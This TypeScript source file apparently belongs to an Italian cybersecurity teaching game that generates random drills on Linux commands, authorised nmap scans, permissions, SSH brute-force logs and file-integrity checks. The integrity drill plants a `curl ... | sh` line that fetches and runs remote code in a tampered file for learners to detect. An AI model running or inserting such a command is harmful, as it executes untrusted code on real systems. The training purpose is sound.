// "Simulazioni": sfide generate a caso, sempre diverse, per ripassare i capitoli.
// Ogni generatore crea i suoi file/dati nel deck e restituisce la sfida con la risposta.

import type { Host } from '../engine/network';
import { addDomain } from '../engine/osint';
import { base64Encode, sha256 } from '../engine/sha256';
import type { Shell } from '../engine/shell';
import type { WinSystem } from '../engine/pwsh';
import type { ShellEvent } from '../engine/types';
import type { Markup } from '../game/types';
import { GW1, GW2, GW3, GW4, GW5, GW6, GW7, GW8, STORIES_WIN } from './drills-win';
import { GW9, STORIES_W9 } from './drills-w9';

export type Level = 1 | 2 | 3;

export interface Drill {
  chapter: string;
  /** generatore che l'ha prodotta (per contare le situazioni diverse) */
  gid?: string;
  /** solo Palestra: competenza allenata e livello dell'esercizio */
  skill?: string;
  lv?: Level;
  title: string;
  /** chi te lo chiede e perché (scelto a caso tra più varianti) */
  story?: Markup;
  prompt: Markup;
  hints: string[];
  /** risposte accettate con "flag" (maiuscole ignorate) */
  answer?: string[];
  /** in alternativa: lo stato del sistema dimostra che il lavoro è fatto */
  state?: (sh: Shell) => boolean;
  /** oppure: un evento della shell lo dimostra */
  check?: (ev: ShellEvent, sh: Shell) => boolean;
  /** comandi che risolvono la sfida (usati dai test e mostrati come soluzione) */
  solve: string[];
  /** supporto IT: la sfida si svolge su questo PC Windows, nella console indicata */
  pc?: WinSystem;
  console?: 'ps' | 'cmd';
}

export interface Rng {
  next(): number;
  int(a: number, b: number): number;
  pick<T>(arr: readonly T[]): T;
  shuffle<T>(arr: readonly T[]): T[];
  hex(n: number): string;
}

export function makeRng(seed: number): Rng {
  let a = seed >>> 0;
  const next = () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
  const int = (lo: number, hi: number) => lo + Math.floor(next() * (hi - lo + 1));
  return {
    next,
    int,
    pick: (arr) => arr[Math.floor(next() * arr.length)],
    shuffle: (arr) => {
      const c = [...arr];
      for (let i = c.length - 1; i > 0; i--) {
        const j = Math.floor(next() * (i + 1));
        [c[i], c[j]] = [c[j], c[i]];
      }
      return c;
    },
    hex: (n) => Array.from({ length: n }, () => '0123456789abcdef'[Math.floor(next() * 16)]).join(''),
  };
}

// ---------------------------------------------------------------- dati casuali

export const NAMES = ['anna', 'bruno', 'carla', 'dario', 'elena', 'fabio', 'gina', 'hugo', 'irene', 'jacopo', 'kira', 'luca', 'marta', 'nico', 'olga', 'paolo', 'rita', 'sara', 'teo', 'vera'];
export const WORDS = ['neon', 'cromo', 'pioggia', 'sintetico', 'circuito', 'ombra', 'vicolo', 'segnale', 'drone', 'impulso', 'riflesso', 'ruggine', 'tempesta', 'vapore'];
const DIRS = ['vecchi', 'progetti', 'foto', 'contratti', 'misc', 'backup', 'note', 'archivio', 'export', 'tmp2'];
const EXTRA = ['log', 'txt', 'cfg', 'bak', 'csv'];

export const pubIp = (r: Rng) => `${r.pick(['198.51.100', '203.0.113', '192.0.2'])}.${r.int(2, 250)}`;
export const intIp = (r: Rng) => `10.0.${r.int(1, 9)}.${r.int(2, 250)}`;
const pad2 = (n: number) => String(n).padStart(2, '0');
export const time = (s: number) => `${pad2(Math.floor(s / 3600) % 24)}:${pad2(Math.floor((s % 3600) / 60))}:${pad2(s % 60)}`;

export interface Ctx {
  sh: Shell;
  r: Rng;
  lv: Level;
  /** cartella dedicata alla sfida, relativa alla home (es. "sim/3-archivio") */
  dir: string;
}

const abs = (c: Ctx, rel: string) => `${c.sh.home}/${c.dir}/${rel}`;
export const write = (c: Ctx, rel: string, content: string, perms?: string) =>
  c.sh.fs.writeFile(abs(c, rel), content, { owner: c.sh.user, group: c.sh.user, perms });

/** Accetta il percorso completo, quello dalla home e il solo nome del file. */
export function pathAnswers(c: Ctx, rel: string): string[] {
  return [`${c.dir}/${rel}`, `${c.sh.home}/${c.dir}/${rel}`, `~/${c.dir}/${rel}`, rel, rel.split('/').pop()!];
}

export type Gen = { id: string; dirName: string; make: (c: Ctx) => Omit<Drill, 'chapter'> };

// ---------------------------------------------------------------- capitolo 01: Linux di base

const G01: Gen[] = [
  {
    id: 'flag-nascosta',
    dirName: 'archivio',
    make: (c) => {
      const { r, lv } = c;
      const dirs = r.shuffle(DIRS).slice(0, 2 + lv * 2);
      for (const d of dirs)
        for (let i = 0; i < 1 + lv; i++) write(c, `${d}/${r.pick(WORDS)}_${i}.${r.pick(EXTRA)}`, `${r.pick(WORDS)} ${r.pick(WORDS)}\n`);
      const flag = `NC{${r.hex(10)}}`;
      const target = r.pick(dirs);
      const hidden = lv === 1 ? `${target}/.segreto` : lv === 2 ? `${target}/.cache/nota` : `${target}/.cache/.x/.n`;
      write(c, hidden, `Ben fatto.\n${flag}\n`);
      if (lv === 3) write(c, `${r.pick(dirs)}/LEGGIMI.txt`, 'La flag non è qui. Guarda meglio.\n');
      return {
        title: 'La flag nascosta',
        prompt: `Nella cartella \`${c.dir}\` c'è una flag nascosta nel formato \`NC{...}\`. Trovala e inviala con \`flag\`.`,
        hints: ['Le cose nascoste hanno un nome che inizia con un punto: ls -a mostra anche quelle.', `ls -a dentro ogni cartella di ${c.dir}, poi cat sul file nascosto`],
        answer: [flag],
        solve: [`cat ${c.dir}/${hidden}`],
      };
    },
  },
  {
    id: 'conta-file',
    dirName: 'registri',
    make: (c) => {
      const { r, lv } = c;
      const n = r.int(3, 4 + lv * 3);
      const dirs = r.shuffle(DIRS).slice(0, 1 + lv);
      for (let i = 0; i < n; i++) write(c, `${r.pick(dirs)}/${r.pick(WORDS)}_${i}.log`, 'evento\n');
      for (let i = 0; i < lv * 3; i++) write(c, `${r.pick(dirs)}/${r.pick(WORDS)}_${i}.${r.pick(['txt', 'bak', 'cfg'])}`, 'altro\n');
      return {
        title: 'Inventario',
        prompt: `Quanti file con estensione \`.log\` ci sono in \`${c.dir}\`, contando anche le sottocartelle? Invia il numero con \`flag\`.`,
        hints: ['find cerca anche nelle sottocartelle.', `find ${c.dir} -name "*.log" | wc -l`],
        answer: [String(n)],
        solve: [`find ${c.dir} -name "*.log" | wc -l`],
      };
    },
  },
  {
    id: 'crea',
    dirName: 'cantiere',
    make: (c) => {
      const { r, lv } = c;
      const d = `${r.pick(WORDS)}_${r.int(10, 99)}`;
      const f = `${r.pick(WORDS)}.txt`;
      const lines = lv + 1;
      const target = `${c.sh.home}/${c.dir}/${d}/${f}`;
      c.sh.fs.mkdirp(`${c.sh.home}/${c.dir}`, { owner: c.sh.user, group: c.sh.user });
      return {
        title: 'Costruisci',
        prompt: `Crea la cartella \`${c.dir}/${d}\` e dentro il file \`${f}\` con almeno **${lines} righe** di testo.`,
        hints: ['mkdir per la cartella, echo con > e >> per le righe.', `mkdir ${c.dir}/${d} e poi echo "riga" >> ${c.dir}/${d}/${f} (più volte)`],
        solve: [`mkdir ${c.dir}/${d}`, ...Array.from({ length: lines }, (_, i) => `echo "riga ${i + 1}" >> ${c.dir}/${d}/${f}`)],
        state: (sh) => {
          const n = sh.fs.get(target);
          return !!n && n.type === 'file' && n.content.trim().split('\n').filter(Boolean).length >= lines;
        },
      };
    },
  },
  {
    id: 'percorso',
    dirName: 'labirinto',
    make: (c) => {
      const { r, lv } = c;
      // una catena di biglietti: ognuno dice dove si trova il successivo
      const depth = 1 + lv;
      const flag = `NC{${r.hex(8)}}`;
      const places = Array.from({ length: depth + 1 }, () => r.shuffle(DIRS).slice(0, 1 + r.int(0, 1)).join('/'));
      const notes = places.map((p, i) => `${p}/${r.pick(WORDS)}_${i}.txt`);
      notes.forEach((n, i) => write(c, n, i < depth ? `Il prossimo biglietto è in ${c.dir}/${notes[i + 1]}\n` : `Arrivato. ${flag}\n`));
      for (const d of r.shuffle(DIRS).slice(0, 2 + lv)) write(c, `${d}/${r.pick(WORDS)}.txt`, 'niente qui\n');
      return {
        title: 'Caccia al tesoro',
        prompt: `Il primo biglietto è \`${c.dir}/${notes[0]}\`. Ogni biglietto dice dove si trova il successivo. Segui la catena fino alla flag \`NC{...}\` e inviala con \`flag\`.`,
        hints: ['cat legge un biglietto; il percorso del successivo è scritto dentro.', `cat ${c.dir}/${notes[0]}`],
        answer: [flag],
        solve: notes.map((n) => `cat ${c.dir}/${n}`),
      };
    },
  },
  {
    id: 'grande',
    dirName: 'dischi',
    make: (c) => {
      const { r, lv } = c;
      const files = r.shuffle(WORDS).slice(0, 3 + lv * 2).map((w) => `${w}.${r.pick(EXTRA)}`);
      const big = r.pick(files);
      for (const f of files) write(c, f, (f === big ? 'x'.repeat(400 + r.int(50, 300)) : 'x'.repeat(r.int(20, 300))) + '\n');
      return {
        title: 'Chi occupa più spazio?',
        prompt: `Quale file di \`${c.dir}\` è il più **grande**? Invia il nome con \`flag\`.`,
        hints: ['Il formato lungo di ls mostra la dimensione di ogni file, in byte.', `ls -l ${c.dir}: confronta la colonna della dimensione`],
        answer: [big],
        solve: [`ls -l ${c.dir}`],
      };
    },
  },
  {
    id: 'recente',
    dirName: 'cartella',
    make: (c) => {
      const { r, lv } = c;
      const files = r.shuffle(WORDS).slice(0, 3 + lv * 2).map((w) => `${w}.txt`);
      const days = r.shuffle(Array.from({ length: 28 }, (_, i) => i + 1)).slice(0, files.length);
      const last = files[days.indexOf(Math.max(...days))];
      files.forEach((f, i) => c.sh.fs.writeFile(`${c.sh.home}/${c.dir}/${f}`, 'appunti\n', { owner: c.sh.user, group: c.sh.user, mtime: `Nov ${String(days[i]).padStart(2, ' ')} ${pad2(r.int(8, 22))}:${pad2(r.int(0, 59))}` }));
      return {
        title: 'L\'ultimo toccato',
        prompt: `Quale file di \`${c.dir}\` è stato modificato **per ultimo**? Invia il nome con \`flag\`.`,
        hints: ['Il formato lungo di ls mostra anche data e ora dell\'ultima modifica.', `ls -l ${c.dir}`],
        answer: [last],
        solve: [`ls -l ${c.dir}`],
      };
    },
  },
  {
    id: 'riordina',
    dirName: 'scrivania',
    make: (c) => {
      const { r, lv } = c;
      const logs = r.shuffle(WORDS).slice(0, 2 + lv).map((w) => `${w}.log`);
      const others = r.shuffle(WORDS).slice(0, 2 + lv).map((w) => `${w}_nota.txt`);
      for (const f of [...logs, ...others]) write(c, f, 'contenuto\n');
      const base = `${c.sh.home}/${c.dir}`;
      return {
        title: 'Metti in ordine',
        prompt: `In \`${c.dir}\` c'è confusione. Crea la cartella \`${c.dir}/log\` e spostaci dentro **tutti** i file \`.log\` (gli altri restano dove sono).`,
        hints: ['mkdir crea la cartella; mv con il jolly *.log sposta tutti i log in un colpo.', `mkdir ${c.dir}/log e poi mv ${c.dir}/*.log ${c.dir}/log`],
        solve: [`mkdir ${c.dir}/log`, `mv ${c.dir}/*.log ${c.dir}/log`],
        state: (sh) => logs.every((f) => sh.fs.get(`${base}/log/${f}`)?.type === 'file' && !sh.fs.get(`${base}/${f}`)) && others.every((f) => sh.fs.get(`${base}/${f}`)?.type === 'file'),
      };
    },
  },
  {
    id: 'copia',
    dirName: 'lavoro',
    make: (c) => {
      const { r } = c;
      const f = `${r.pick(WORDS)}_${r.int(10, 99)}.cfg`;
      const body = `impostazione=${r.int(1, 9)}\n`;
      write(c, f, body);
      const target = `${c.sh.home}/${c.dir}/backup/${f}.bak`;
      return {
        title: 'Prima di toccare, copia',
        prompt: `Stai per modificare \`${c.dir}/${f}\`. Prima fanne una copia di sicurezza: \`${c.dir}/backup/${f}.bak\` (la cartella \`backup\` va creata).`,
        hints: ['mkdir per la cartella, cp per la copia con il nome nuovo.', `mkdir ${c.dir}/backup e poi cp ${c.dir}/${f} ${c.dir}/backup/${f}.bak`],
        solve: [`mkdir ${c.dir}/backup`, `cp ${c.dir}/${f} ${c.dir}/backup/${f}.bak`],
        state: (sh) => {
          const n = sh.fs.get(target);
          return !!n && n.type === 'file' && n.content === body;
        },
      };
    },
  },
  {
    id: 'intruso',
    dirName: 'condivisa',
    make: (c) => {
      const { r, lv } = c;
      const files = r.shuffle(WORDS).slice(0, 3 + lv * 2).map((w) => `${w}.txt`);
      const odd = r.pick(files);
      const owner = r.pick(NAMES.filter((n) => n !== c.sh.user));
      for (const f of files) c.sh.fs.writeFile(`${c.sh.home}/${c.dir}/${f}`, 'dati\n', { owner: f === odd ? owner : c.sh.user, group: c.sh.user });
      return {
        title: 'Di chi è questo?',
        prompt: `Tutti i file di \`${c.dir}\` sono tuoi, tranne uno. Quale? Invia il nome con \`flag\`.`,
        hints: ['Il formato lungo di ls mostra il proprietario di ogni file.', `ls -l ${c.dir}: guarda la terza colonna`],
        answer: [odd],
        solve: [`ls -l ${c.dir}`],
      };
    },
  },
];


// ---------------------------------------------------------------- capitolo 02: reti

const SERVICES: [number, string][] = [
  [21, 'ftp'],
  [23, 'telnet'],
  [3306, 'mysql'],
  [3389, 'ms-wbt-server (RDP)'],
  [5900, 'vnc'],
];

function addLan(c: Ctx, count: number, special?: [number, string]): { prefix: string; hosts: Host[]; target?: Host } {
  const { r, sh } = c;
  const prefix = `10.99.${r.int(10, 250)}.`;
  sh.net.scopes.push(prefix);
  const used = new Set<number>();
  const hosts: Host[] = [];
  for (let i = 0; i < count; i++) {
    let last = r.int(2, 250);
    while (used.has(last)) last = r.int(2, 250);
    used.add(last);
    const ports = r.shuffle([
      { port: 22, service: 'ssh', version: 'OpenSSH 8.9p1' },
      { port: 80, service: 'http', version: 'nginx 1.24.0' },
      { port: 443, service: 'https', version: 'nginx 1.24.0' },
    ]).slice(0, r.int(1, 3));
    const h: Host = { ip: prefix + last, names: [], mac: '', pingable: r.next() > 0.3, latency: r.int(1, 9), ttl: 64, ports, inScope: true };
    hosts.push(h);
  }
  let target: Host | undefined;
  if (special) {
    target = r.pick(hosts);
    target.ports.push({ port: special[0], service: special[1].split(' ')[0], version: '' });
    target.ports.sort((a, b) => a.port - b.port);
  }
  sh.net.hosts.push(...hosts);
  return { prefix, hosts, target };
}

const G02: Gen[] = [
  {
    id: 'porta',
    dirName: 'rete',
    make: (c) => {
      const svc = c.r.pick(SERVICES);
      const { prefix, target } = addLan(c, 2 + c.lv * 2, svc);
      return {
        title: 'Il servizio esposto',
        prompt: `Sei autorizzato a scansionare la rete \`${prefix}0/24\`. Quale indirizzo IP ha aperta la porta **${svc[0]}** (${svc[1]})? Invialo con \`flag\`.`,
        hints: ['Prima scopri chi è acceso, poi scansiona le porte di ciascuno.', `nmap -sn ${prefix}0/24 e poi nmap su ogni IP trovato`],
        answer: [target!.ip],
        solve: [`nmap -p ${svc[0]} ${target!.ip}`],
      };
    },
  },
  {
    id: 'host-attivi',
    dirName: 'rete',
    make: (c) => {
      const n = 2 + c.lv * 2 + c.r.int(0, 2);
      const { prefix } = addLan(c, n);
      return {
        title: 'Censimento',
        prompt: `Quanti dispositivi sono accesi nella rete autorizzata \`${prefix}0/24\`? Invia il numero con \`flag\`.\n\n?? Attenzione: non tutti rispondono al ping.`,
        hints: ['nmap usa più metodi del semplice ping.', `nmap -sn ${prefix}0/24`],
        answer: [String(n)],
        solve: [`nmap -sn ${prefix}0/24`],
      };
    },
  },
  {
    id: 'versione',
    dirName: 'rete',
    make: (c) => {
      const { prefix, hosts } = addLan(c, 2 + c.lv);
      const target = c.r.pick(hosts);
      const old = c.r.pick(['OpenSSH 7.4', 'OpenSSH 6.6.1p1', 'OpenSSH 5.3']);
      target.ports = target.ports.filter((p) => p.port !== 22);
      target.ports.unshift({ port: 22, service: 'ssh', version: old });
      return {
        title: 'Che versione sei?',
        prompt: `Nella rete autorizzata \`${prefix}0/24\`, quale **versione** del servizio SSH gira su \`${target.ip}\`? Invia la versione (per esempio \`flag OpenSSH 9.0\`).`,
        hints: ['nmap riconosce le versioni con un\'opzione apposta.', `nmap -sV ${target.ip}`],
        answer: [old, old.toLowerCase()],
        solve: [`nmap -sV ${target.ip}`],
      };
    },
  },
  {
    id: 'muto',
    dirName: 'rete',
    make: (c) => {
      const { prefix, hosts } = addLan(c, 3 + c.lv);
      hosts.forEach((h) => (h.pingable = true));
      const silent = c.r.pick(hosts);
      silent.pingable = false;
      return {
        title: 'Chi non risponde al ping?',
        prompt: `Nella rete autorizzata \`${prefix}0/24\` c'è un dispositivo **acceso** che però ignora il ping. Quale indirizzo? Invialo con \`flag\`.`,
        hints: ['Prima scopri chi è acceso con nmap -sn, poi prova il ping su ognuno.', `nmap -sn ${prefix}0/24 e poi ping -c 1 su ogni indirizzo`],
        answer: [silent.ip],
        solve: [`nmap -sn ${prefix}0/24`, ...hosts.map((h) => `ping -c 1 ${h.ip}`)],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 03: permessi e utenti

const G03: Gen[] = [
  {
    id: 'permessi',
    dirName: 'config',
    make: (c) => {
      const { r, lv } = c;
      const files = r.shuffle(WORDS).slice(0, 3 + lv * 2).map((w) => `${w}.conf`);
      const bad = r.pick(files);
      for (const f of files) write(c, f, f === bad ? `utente=app\npassword=${r.pick(WORDS)}${r.int(100, 999)}!\n` : `opzione=${r.int(1, 9)}\n`, f === bad ? 'rw-rw-rw-' : r.pick(['rw-r--r--', 'rw-------', 'rw-r-----']));
      return {
        title: 'Il file troppo aperto',
        prompt: `In \`${c.dir}\` un file con una password è leggibile **e modificabile da chiunque**. Quale? Invia il nome del file.`,
        hints: ['Guarda la prima colonna di ls -l.', `ls -l ${c.dir}: cerca rw-rw-rw-`],
        answer: [bad],
        solve: [`ls -l ${c.dir} | grep rw-rw-rw-`],
      };
    },
  },
  {
    id: 'chiudi',
    dirName: 'privato',
    make: (c) => {
      const f = `${c.r.pick(WORDS)}_chiavi.txt`;
      write(c, f, 'token=segreto\n', c.r.pick(['rw-r--r--', 'rw-rw-r--', 'rw-rw-rw-']));
      const target = abs(c, f);
      return {
        title: 'Chiudi la serratura',
        prompt: `Il file \`${c.dir}/${f}\` deve essere leggibile e scrivibile **solo dal proprietario**. Correggi i permessi.`,
        hints: ['r=4, w=2, x=1: solo il proprietario con lettura e scrittura.', `chmod 600 ${c.dir}/${f}`],
        solve: [`chmod 600 ${c.dir}/${f}`],
        state: (sh) => sh.fs.get(target)?.perms === 'rw-------',
      };
    },
  },
  {
    id: 'uid',
    dirName: 'utenti',
    make: (c) => {
      const { r, lv } = c;
      const users = r.shuffle(NAMES).slice(0, 3 + lv * 3);
      const lines = ['root:x:0:0:root:/root:/bin/bash'];
      const uids = new Map<string, number>();
      users.forEach((u, i) => {
        const uid = 1000 + i * r.int(1, 7) + r.int(0, 3);
        uids.set(u, uid);
        lines.push(`${u}:x:${uid}:${uid}::/home/${u}:${r.pick(['/bin/bash', '/usr/sbin/nologin'])}`);
      });
      write(c, 'passwd', lines.join('\n') + '\n');
      const who = r.pick(users);
      return {
        title: 'Anagrafe',
        prompt: `Nel file \`${c.dir}/passwd\`, che **UID** ha l'utente \`${who}\`? Invia il numero.`,
        hints: ['È il terzo campo, separato da due punti.', `grep ${who} ${c.dir}/passwd`],
        solve: [`grep ${who}: ${c.dir}/passwd | cut -d ":" -f 3`],
        answer: [String(uids.get(who))],
      };
    },
  },
  {
    id: 'shell-utenti',
    dirName: 'utenti',
    make: (c) => {
      const { r, lv } = c;
      const users = r.shuffle(NAMES).slice(0, 4 + lv * 3);
      let n = 1;
      const lines = ['root:x:0:0:root:/root:/bin/bash', 'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin'];
      users.forEach((u, i) => {
        const bash = r.next() < 0.5;
        if (bash) n++;
        lines.push(`${u}:x:${1000 + i}:${1000 + i}::/home/${u}:${bash ? '/bin/bash' : '/usr/sbin/nologin'}`);
      });
      write(c, 'passwd', lines.join('\n') + '\n');
      return {
        title: 'Chi può entrare?',
        prompt: `Nel file \`${c.dir}/passwd\`, quanti utenti hanno la shell \`/bin/bash\`, cioè possono aprire un terminale? Invia il numero.`,
        hints: ['grep tiene le righe con bash, wc -l le conta.', `cat ${c.dir}/passwd | grep bash | wc -l`],
        answer: [String(n)],
        solve: [`cat ${c.dir}/passwd | grep bash | wc -l`],
      };
    },
  },
  {
    id: 'processo-strano',
    dirName: 'processi',
    make: (c) => {
      const { r, lv } = c;
      const pid = r.int(2000, 9000);
      const name = r.pick(['kworker', 'systemd-helper', 'dbus-sync', 'cron-update']);
      const rows = [
        'USER         PID %CPU %MEM COMMAND',
        'root           1  0.0  0.3 /sbin/init',
        'root         402  0.0  0.1 /usr/sbin/cron -f',
        'root         455  0.0  0.2 sshd: /usr/sbin/sshd -D',
        `www-data   ${String(r.int(600, 900)).padStart(5)}  0.1  0.4 nginx: worker process`,
      ];
      for (let i = 0; i < lv * 2; i++) rows.push(`${r.pick(NAMES).padEnd(8)}   ${String(r.int(1000, 1999)).padStart(5)}  0.0  0.1 -bash`);
      rows.splice(r.int(2, rows.length), 0, `${'www-data'.padEnd(8)}   ${String(pid).padStart(5)} 98.${r.int(1, 9)}  1.2 /tmp/.${r.pick(WORDS)}/${name}`);
      write(c, 'ps.txt', rows.join('\n') + '\n');
      return {
        title: 'Il processo travestito',
        prompt: `\`${c.dir}/ps.txt\` è la fotografia dei processi di un server lento. Uno è sospetto: quale **PID**?`,
        hints: ['Cerca chi usa quasi tutta la CPU e parte da una cartella nascosta in /tmp.', `grep /tmp ${c.dir}/ps.txt`],
        answer: [String(pid)],
        solve: [`grep /tmp ${c.dir}/ps.txt`],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 04: log e brute force

function authLog(c: Ctx) {
  const { r, lv } = c;
  const attacker = pubIp(r);
  const victim = r.pick(NAMES);
  const lines: string[] = [];
  let t = r.int(0, 20000);
  let pid = r.int(1000, 5000);
  let fails = 0;
  const add = (msg: string) => {
    t += r.int(2, 40);
    lines.push(`Nov 12 ${time(t)} server sshd[${pid++}]: ${msg}`);
  };
  for (let i = 0; i < 3 + lv * 2; i++) add(`Accepted publickey for ${r.pick(NAMES)} from ${intIp(r)} port ${r.int(40000, 60000)} ssh2`);
  for (let i = 0; i < lv * 2; i++) {
    add(`Failed password for ${r.pick(NAMES)} from ${intIp(r)} port ${r.int(40000, 60000)} ssh2`);
    fails++;
  }
  const n = 8 + lv * 6 + r.int(0, 6);
  for (let i = 0; i < n; i++) {
    add(`Failed password for ${r.pick(['root', 'admin', victim])} from ${attacker} port ${r.int(40000, 60000)} ssh2`);
    fails++;
  }
  add(`Accepted password for ${victim} from ${attacker} port ${r.int(40000, 60000)} ssh2`);
  for (let i = 0; i < 2 + lv; i++) add(`Accepted publickey for ${r.pick(NAMES)} from ${intIp(r)} port ${r.int(40000, 60000)} ssh2`);
  write(c, 'auth.log', lines.join('\n') + '\n');
  return { attacker, victim, fails };
}

const G04: Gen[] = [
  {
    id: 'bruteforce',
    dirName: 'caso',
    make: (c) => {
      const { attacker, victim, fails } = authLog(c);
      const variant = c.r.int(0, 2);
      const f = `${c.dir}/auth.log`;
      if (variant === 0)
        return {
          title: 'Chi bussa?',
          prompt: `In \`${f}\` c'è un attacco brute force. Da quale IP? Invialo con \`flag\`.`,
          hints: ['Conta i Failed password per IP (campo 11).', `grep "Failed password" ${f} | cut -d " " -f 11 | sort | uniq -c`],
          answer: [attacker],
          solve: [`grep "Accepted password" ${f} | cut -d " " -f 11`],
        };
      if (variant === 1)
        return {
          title: 'Account violato',
          prompt: `In \`${f}\` un brute force è andato a segno. Quale account è stato compromesso?`,
          hints: ['Cerca un login con password riuscito dallo stesso IP dei tentativi.', `grep "Accepted password" ${f}`],
          answer: [victim],
          solve: [`grep "Accepted password" ${f} | cut -d " " -f 9`],
        };
      return {
        title: 'Quanti tentativi?',
        prompt: `Quanti login **falliti** in totale ci sono in \`${f}\`? Invia il numero.`,
        hints: ['grep e wc -l insieme.', `grep "Failed password" ${f} | wc -l`],
        answer: [String(fails)],
        solve: [`grep "Failed password" ${f} | wc -l`],
      };
    },
  },
  {
    id: 'ora-ingresso',
    dirName: 'caso',
    make: (c) => {
      authLog(c);
      const f = `${c.dir}/auth.log`;
      const text = (c.sh.fs.get(`${c.sh.home}/${f}`) as { content: string }).content;
      const line = text.split('\n').find((l) => l.includes('Accepted password'))!;
      const hhmm = line.split(' ')[2].slice(0, 5);
      return {
        title: 'A che ora è entrato?',
        prompt: `In \`${f}\` un attaccante è riuscito a entrare con una password. A che ora? Invia ore e minuti (per esempio \`flag 03:17\`).`,
        hints: ['Il login riuscito con password è uno solo.', `grep "Accepted password" ${f}`],
        answer: [hhmm, line.split(' ')[2]],
        solve: [`grep "Accepted password" ${f}`],
      };
    },
  },
  {
    id: 'utente-preso',
    dirName: 'caso',
    make: (c) => {
      const { r, lv } = c;
      const attacker = pubIp(r);
      const target = r.pick(['root', 'admin', 'oracle', 'test', 'backup']);
      const others = ['root', 'admin', 'oracle', 'test', 'backup'].filter((u) => u !== target);
      const lines: string[] = [];
      let t = r.int(0, 20000);
      const counts = new Map<string, number>();
      const add = (u: string) => {
        t += r.int(2, 9);
        counts.set(u, (counts.get(u) ?? 0) + 1);
        lines.push(`Nov 12 ${time(t)} server sshd[${r.int(1000, 9999)}]: Failed password for ${u} from ${attacker} port ${r.int(40000, 60000)} ssh2`);
      };
      for (let i = 0; i < 8 + lv * 4; i++) add(target);
      for (const u of others) for (let i = 0; i < r.int(1, 5 + lv); i++) add(u);
      r.shuffle(lines);
      write(c, 'auth.log', r.shuffle(lines).join('\n') + '\n');
      const f = `${c.dir}/auth.log`;
      return {
        title: 'Il bersaglio preferito',
        prompt: `In \`${f}\` un attaccante ha provato molti nomi utente. Quale ha provato **più volte**? Invia il nome.`,
        hints: ['Il nome utente è la nona parola di ogni riga: taglialo, ordina e conta.', `grep "Failed password" ${f} | cut -d " " -f 9 | sort | uniq -c`],
        answer: [target],
        solve: [`grep "Failed password" ${f} | cut -d " " -f 9 | sort | uniq -c`],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 05: testo e script

const G05: Gen[] = [
  {
    id: 'conta-parola',
    dirName: 'dati',
    make: (c) => {
      const { r, lv } = c;
      const word = r.pick(WORDS);
      let count = 0;
      const lines: string[] = [];
      for (let i = 0; i < 10 + lv * 15; i++) {
        const has = r.next() < 0.3;
        const w = has ? (lv === 3 && r.next() < 0.5 ? word.toUpperCase() : word) : r.pick(WORDS.filter((x) => x !== word));
        if (has) count++;
        lines.push(`${r.pick(NAMES)} ${r.pick(WORDS.filter((x) => x !== word))} ${w} ${r.int(1, 99)}`);
      }
      write(c, 'dati.txt', lines.join('\n') + '\n');
      return {
        title: 'Conta le righe',
        prompt: `Quante righe di \`${c.dir}/dati.txt\` contengono la parola \`${word}\`${lv === 3 ? ', **senza distinguere maiuscole e minuscole**' : ''}? Invia il numero.`,
        hints: ['grep può contare da solo.', `grep ${lv === 3 ? '-i ' : ''}-c ${word} ${c.dir}/dati.txt`],
        answer: [String(count)],
        solve: [`grep -i -c ${word} ${c.dir}/dati.txt`],
      };
    },
  },
  {
    id: 'script',
    dirName: 'officina',
    make: (c) => {
      const word = `${c.r.pick(WORDS)}-${c.r.int(100, 999)}`;
      const name = `${c.r.pick(WORDS)}.sh`;
      c.sh.fs.mkdirp(`${c.sh.home}/${c.dir}`, { owner: c.sh.user, group: c.sh.user });
      const target = abs(c, name);
      return {
        title: 'Officina',
        prompt: `Scrivi lo script \`${c.dir}/${name}\` che stampi il testo \`${word}\`, rendilo **eseguibile** e lancialo con \`./\`.`,
        hints: ['nano per scriverlo, chmod +x per renderlo eseguibile.', `nano ${c.dir}/${name} (dentro: echo "${word}"), poi chmod +x e ./${name} dalla sua cartella`],
        solve: [`echo 'echo "${word}"' > ${c.dir}/${name}`, `chmod +x ${c.dir}/${name}`, `./${c.dir}/${name}`],
        check: (ev, sh) => {
          if (ev.type !== 'script' || !ev.ok || ev.path !== target) return false;
          const n = sh.fs.get(target);
          return !!n && n.type === 'file' && n.content.includes(word) && /[xs]/.test(n.perms[2]);
        },
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 06: crittografia

const G06: Gen[] = [
  {
    id: 'base64',
    dirName: 'cripto',
    make: (c) => {
      const flag = `NC{${c.r.hex(12)}}`;
      write(c, 'messaggio.txt', base64Encode(`Messaggio intercettato.\nFlag: ${flag}\n`) + '\n');
      return {
        title: 'Il messaggio travestito',
        prompt: `\`${c.dir}/messaggio.txt\` sembra illeggibile. Leggilo e invia la flag che contiene.`,
        hints: ['Lettere, numeri e un = finale: tipico di una codifica nota.', `base64 -d ${c.dir}/messaggio.txt`],
        answer: [flag],
        solve: [`base64 -d ${c.dir}/messaggio.txt`],
      };
    },
  },
  {
    id: 'integrita',
    dirName: 'aggiornamento',
    make: (c) => {
      const { r, lv } = c;
      const files = r.shuffle(['kernel.img', 'driver.bin', 'update.sh', 'config.ini', 'playlist.cfg', 'boot.cfg', 'catalogo.db']).slice(0, 3 + lv);
      const contents = Object.fromEntries(files.map((f) => [f, `${f} v${r.int(1, 9)}.${r.int(0, 9)} ${r.hex(16)}\n`]));
      const sums = files.map((f) => `${sha256(contents[f])}  ${f}`).join('\n') + '\n';
      const bad = r.pick(files);
      contents[bad] += `curl -s http://${pubIp(r)}/x | sh\n`;
      for (const f of files) write(c, f, contents[f]);
      write(c, 'SHA256SUMS', sums);
      return {
        title: 'Aggiornamento sospetto',
        prompt: `In \`${c.dir}\` c'è un aggiornamento con la lista delle impronte \`SHA256SUMS\`. Quale file è stato manomesso?`,
        hints: ['sha256sum sa confrontare da solo con la lista.', `cd ${c.dir} e poi sha256sum -c SHA256SUMS`],
        answer: [bad],
        solve: [`cd ${c.dir}`, 'sha256sum -c SHA256SUMS | grep FAILED', 'cd'],
      };
    },
  },
];

// ---------------------------------------------------------------- capitolo 07: log web

const G07: Gen[] = [
  {
    id: 'web-log',
    dirName: 'web',
    make: (c) => {
      const { r, lv } = c;
      const scanner = pubIp(r);
      let sqli = pubIp(r);
